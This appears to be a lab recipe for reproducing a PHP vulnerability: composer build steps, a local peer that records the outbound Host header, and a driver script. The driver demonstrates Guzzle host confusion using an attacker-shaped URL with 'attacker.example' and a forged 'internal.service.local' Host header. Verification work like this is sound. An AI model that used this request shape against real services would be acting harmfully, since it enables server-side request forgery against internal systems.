# PHP — build + driver recipe

This is the one stack that previously reached `verified` (Guzzle host confusion):
`php-cli` plus `composer install`, a loopback peer recording the outbound
`Host` header, and a client driver.

`php-cli`, the common extensions (`curl`, `mbstring`, `xml`, `sqlite3`, `zip`,
`bcmath`) and `composer` are baked in.

## Build

```bash
composer install --no-interaction --no-progress --prefer-dist
```

The only verified run to date used exactly this, with the Aliyun Composer
mirror configured globally.

## Driver shape

Split into two files, mirroring the run that worked:

- `peer` — `peer_recorder.py --mode http --port 8273` stands in for the remote
  endpoint and records the `Host` header the library sent.
- `driver` — a script that calls the library under test.

```php
<?php
// driver.php — run: php driver.php 8273
require __DIR__ . '/../../vendor/autoload.php';

$port = (int)($argv[1] ?? 8273);
$client = new GuzzleHttp\Client(['timeout' => 5]);

// attacker-controlled authority/URL shape reaching the cited sink
$uri = 'http://attacker.example:127.0.0.1:' . $port . '/resource';

$res = $client->request('GET', $uri, [
    'headers' => ['Host' => 'internal.service.local'],   // forged authority
]);
echo "driver: status=" . $res->getStatusCode() . "\n";
echo "driver: body=" . (string) $res->getBody() . "\n";
```

Runner wiring:

```bash
PEER_CMD="python3 $LAB/peer_recorder.py --mode http --port 8273 --log $LAB/peer_hits.log"
DRIVER_CMD="php $LAB/driver.php 8273"
OBSERVE_CMD="grep -E 'HTTP GET|Host=' $LAB/peer_hits.log"
```

## Observe

```bash
OBSERVE_CMD="cat $LAB/peer_hits.log"
```

`verified` observation = the peer line showing the request reached the cited
sink with the forged authority (`Host=internal.service.local` for host
confusion; the oversized/malformed value for parser bugs), plus the driver's
status line.

## Gotchas

- `allow_url_fopen` / `curl` proxy env: unset `HTTP_PROXY` inside the lab if it
  would redirect loopback traffic through an external proxy.
- `display_errors` on: `php -d display_errors=1 -d error_reporting=E_ALL`.
- For extension-level bugs, the driver needs the C extension, not the userland
  wrapper — build the extension with `phpize` (provided by `php-dev`, install via
  `p6_lab.py --provision`) and record that prerequisite if it cannot be built.